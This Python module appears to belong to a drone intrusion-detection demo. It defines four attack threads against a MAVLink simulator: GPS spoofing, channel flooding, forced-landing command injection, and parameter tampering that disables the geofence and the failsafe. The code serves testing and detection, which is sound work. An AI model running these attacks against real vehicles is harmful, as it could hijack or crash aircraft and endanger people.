"""The four demo attack scenarios. Each runs as an independent thread and
connects to SITL on a port separate from the telemetry reader, so injected
traffic never contends with the live radar connection.

GPSSpoofingAttack is the only scenario that needs a real dataset. Drop it in
Mirsad_Data/processed/gps_spoofing/*.csv (populated automatically by
ingest_all.py + retrain_all.py) with at least latitude_deg, longitude_deg,
and altitude columns. If none is found, the class falls back to generating
simple fake coordinates so a demo isn't blocked on missing data.
"""

import os
import glob
import threading
import time
import random
import pandas as pd
from pymavlink import mavutil

try:
    from config import ATTACK_CONNECTION, PROCESSED_ROOT
except ImportError:
    ATTACK_CONNECTION = 'udpin:127.0.0.1:14551'
    PROCESSED_ROOT = 'Mirsad_Data/processed'


class AttackState:
    """Attack lifecycle states, giving the dashboard finer status than a plain on/off."""
    READY = "READY"
    RUNNING = "RUNNING"
    STOPPING = "STOPPING"
    FAILED = "FAILED"


class BaseAttack:
    """Shared base class: manages the thread, start/stop, and state for every attack."""

    name = "base"

    def __init__(self, connection_string=ATTACK_CONNECTION):
        self.connection_string = connection_string
        self.connection = None
        self._running = False
        self._thread = None
        self.state = AttackState.READY
        self.last_error = None

    def connect(self):
        if self.connection is None:
            self.connection = mavutil.mavlink_connection(self.connection_string)
            self.connection.wait_heartbeat(timeout=15)

    def start(self):
        if self._running:
            return
        self._running = True
        self.state = AttackState.RUNNING
        self.last_error = None
        self._thread = threading.Thread(target=self._run_safe, daemon=True)
        self._thread.start()

    def stop(self):
        self.state = AttackState.STOPPING
        self._running = False

    def is_running(self):
        return self._running

    def _run_safe(self):
        try:
            self._run()
        except Exception as e:
            self.last_error = str(e)
            self.state = AttackState.FAILED
            self._running = False
            print(f"[{self.name}] attack failed: {e}")
            return
        self.state = AttackState.READY

    def _run(self):
        raise NotImplementedError


class GPSSpoofingAttack(BaseAttack):
    """
    Scenario 1: GPS spoofing. Sends fake GPS_INPUT packets built from a
    real dataset (UAV-GPS-Spoofing-Dataset).
    """

    name = "gps_spoofing"

    def __init__(self, connection_string=ATTACK_CONNECTION,
                 dataset_folder=os.path.join(PROCESSED_ROOT, 'gps_spoofing')):
        super().__init__(connection_string)
        self.dataset_folder = dataset_folder
        self.patterns = self._load_dataset()

    def _load_dataset(self):
        candidates = glob.glob(os.path.join(self.dataset_folder, "**/*.csv"), recursive=True)
        for path in candidates:
            try:
                df = pd.read_csv(path)
                cols = {c.lower(): c for c in df.columns}
                if all(k in cols for k in ('latitude_deg', 'longitude_deg', 'altitude')) or \
                   all(k in cols for k in ('lat', 'lon', 'alt')):
                    print(f"[GPSSpoofingAttack] loaded dataset: {path}")
                    df = df.rename(columns={v: k for k, v in cols.items()})
                    return df.to_dict('records')
            except Exception as e:
                print(f"[GPSSpoofingAttack] failed to read {path}: {e}")

        print("[GPSSpoofingAttack] no real dataset found - "
              "using fallback coordinates for the demo only.")
        return None

    def _run(self):
        self.connect()
        idx = 0
        use_fallback = self.patterns is None
        base_lat, base_lon = 30.0444, 31.2357  # Cairo, default fallback origin

        while self._running:
            if use_fallback:
                lat = base_lat + random.uniform(-0.05, 0.05)
                lon = base_lon + random.uniform(-0.05, 0.05)
                alt = 50.0
            else:
                row = self.patterns[idx % len(self.patterns)]
                lat = float(row.get('latitude_deg', row.get('lat')))
                lon = float(row.get('longitude_deg', row.get('lon')))
                alt = float(row.get('altitude', row.get('alt', 50.0)))
                idx += 1

            try:
                self.connection.mav.gps_input_send(
                    0, 0, 8 | 16 | 32, 0, 0, 3,
                    int(lat * 1e7), int(lon * 1e7), int(alt * 1000),
                    1, 1, 0, 0, 0, 1, 1, 1, 10
                )
            except Exception:
                pass
            time.sleep(0.1)


class SignalJammingAttack(BaseAttack):
    """
    Scenario 2: signal jamming. Floods the MAVLink channel with excess
    messages (DoS-style) to simulate frequency loss, and sends fake
    RADIO_STATUS values (low RSSI/high noise) to simulate signal degradation.
    """

    name = "signal_jamming"

    def _run(self):
        self.connect()
        while self._running:
            try:
                # Simulate degraded signal quality
                self.connection.mav.radio_status_send(
                    rssi=10, remrssi=10, txbuf=0, noise=200,
                    remnoise=200, rxerrors=999, fixed=0
                )
                # Flood with extra empty heartbeats to simulate channel congestion
                for _ in range(20):
                    self.connection.mav.heartbeat_send(
                        mavutil.mavlink.MAV_TYPE_GCS,
                        mavutil.mavlink.MAV_AUTOPILOT_INVALID, 0, 0, 0
                    )
            except Exception:
                pass
            time.sleep(0.2)


class CommandInjectionAttack(BaseAttack):
    """
    Scenario 3: command injection. Sends an unsigned MAV_CMD_NAV_LAND
    (forced landing) from an untrusted station, simulating an attacker
    taking control of the vehicle.
    """

    name = "command_injection"

    def _run(self):
        self.connect()
        while self._running:
            try:
                self.connection.mav.command_long_send(
                    self.connection.target_system,
                    self.connection.target_component,
                    mavutil.mavlink.MAV_CMD_NAV_LAND,
                    0, 0, 0, 0, 0, 0, 0, 0
                )
            except Exception:
                pass
            time.sleep(1.0)


class ParameterTamperingAttack(BaseAttack):
    """
    Scenario 4: parameter tampering. Changes sensitive parameters
    (e.g. WPNAV_SPEED) to dangerous values in flight, forcing unsafe
    behavior (runaway speed, disabled safety checks).
    """

    name = "parameter_tampering"

    DANGEROUS_PARAMS = {
        'WPNAV_SPEED': 2000,     # normal cruise is typically ~250-500
        'FENCE_ENABLE': 0,       # disables the safe-flight geofence
        'FS_THR_ENABLE': 0,      # disables the signal-loss fail-safe
    }

    def _run(self):
        self.connect()
        while self._running:
            for param_name, value in self.DANGEROUS_PARAMS.items():
                try:
                    self.connection.mav.param_set_send(
                        self.connection.target_system,
                        self.connection.target_component,
                        param_name.encode('utf-8'),
                        float(value),
                        mavutil.mavlink.MAV_PARAM_TYPE_REAL32
                    )
                except Exception:
                    pass
                time.sleep(0.3)
            time.sleep(2.0)


ATTACK_REGISTRY = {
    GPSSpoofingAttack.name: GPSSpoofingAttack,
    SignalJammingAttack.name: SignalJammingAttack,
    CommandInjectionAttack.name: CommandInjectionAttack,
    ParameterTamperingAttack.name: ParameterTamperingAttack,
}
